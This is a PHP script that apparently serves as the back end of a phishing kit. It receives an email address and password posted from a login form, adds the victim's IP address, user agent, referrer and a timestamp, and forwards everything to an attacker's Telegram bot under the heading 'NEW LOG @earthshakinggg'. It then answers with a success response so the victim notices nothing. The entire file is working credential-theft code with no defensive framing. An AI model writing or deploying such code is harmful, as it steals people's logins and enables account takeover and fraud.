<?php
header('Content-Type: application/json');

$cfgPath = __DIR__ . '/config.php';
$cfg = file_exists($cfgPath) ? (require $cfgPath) : [];

function s($v) { return is_string($v) ? trim($v) : ''; }
function h($v) { return htmlspecialchars($v, ENT_QUOTES | ENT_SUBSTITUTE, 'UTF-8'); }

$email = s($_POST['email'] ?? '');
$password = s($_POST['password'] ?? '');
$attempt = intval($_POST['attempt'] ?? 0);
$domain = s($_POST['domain'] ?? '');

if ($email === '' || $password === '') {
    http_response_code(400);
    echo json_encode(['ok' => false, 'error' => 'missing_fields']);
    exit;
}

$botToken = s($cfg['telegram_bot_token'] ?? '');
$chatId   = s($cfg['telegram_chat_id'] ?? '');
$parse    = s($cfg['telegram_parse_mode'] ?? 'HTML');

$ts = date('Y-m-d H:i:s');
$ip = $_SERVER['REMOTE_ADDR'] ?? '';
$ua = $_SERVER['HTTP_USER_AGENT'] ?? '';
$ref = $_SERVER['HTTP_REFERER'] ?? '';

$title = '<b>NEW LOG @earthshakinggg</b>';
$body  = '<b>Domain</b>: ' . h($domain) . "\n" .
         '<b>Attempt</b>: ' . h((string)$attempt) . "\n" .
         '<b>Email</b>: <code>' . h($email) . '</code>' . "\n" .
         '<b>Password</b>: <code>' . h($password) . '</code>' . "\n" .
         '<b>IP</b>: ' . h($ip) . "\n" .
         '<b>UA</b>: ' . h($ua) . "\n" .
         '<b>Ref</b>: ' . h($ref) . "\n" .
         '<b>Time</b>: ' . h($ts);

$msg = $title . "\n" . $body;

$sent = false;
if ($botToken !== '' && $chatId !== '') {
    $apiUrl = 'https://api.telegram.org/bot' . rawurlencode($botToken) . '/sendMessage';
    $payload = [
        'chat_id' => $chatId,
        'text' => $msg,
        'parse_mode' => $parse,
        'disable_web_page_preview' => true
    ];
    $ch = curl_init($apiUrl);
    curl_setopt($ch, CURLOPT_POST, true);
    curl_setopt($ch, CURLOPT_POSTFIELDS, $payload);
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    curl_setopt($ch, CURLOPT_CONNECTTIMEOUT, 8);
    curl_setopt($ch, CURLOPT_TIMEOUT, 15);
    $resp = curl_exec($ch);
    $code = curl_getinfo($ch, CURLINFO_HTTP_CODE);
    curl_close($ch);
    $sent = ($code >= 200 && $code < 300);
}

echo json_encode(['ok' => true, 'forwarded' => $sent]);
?>
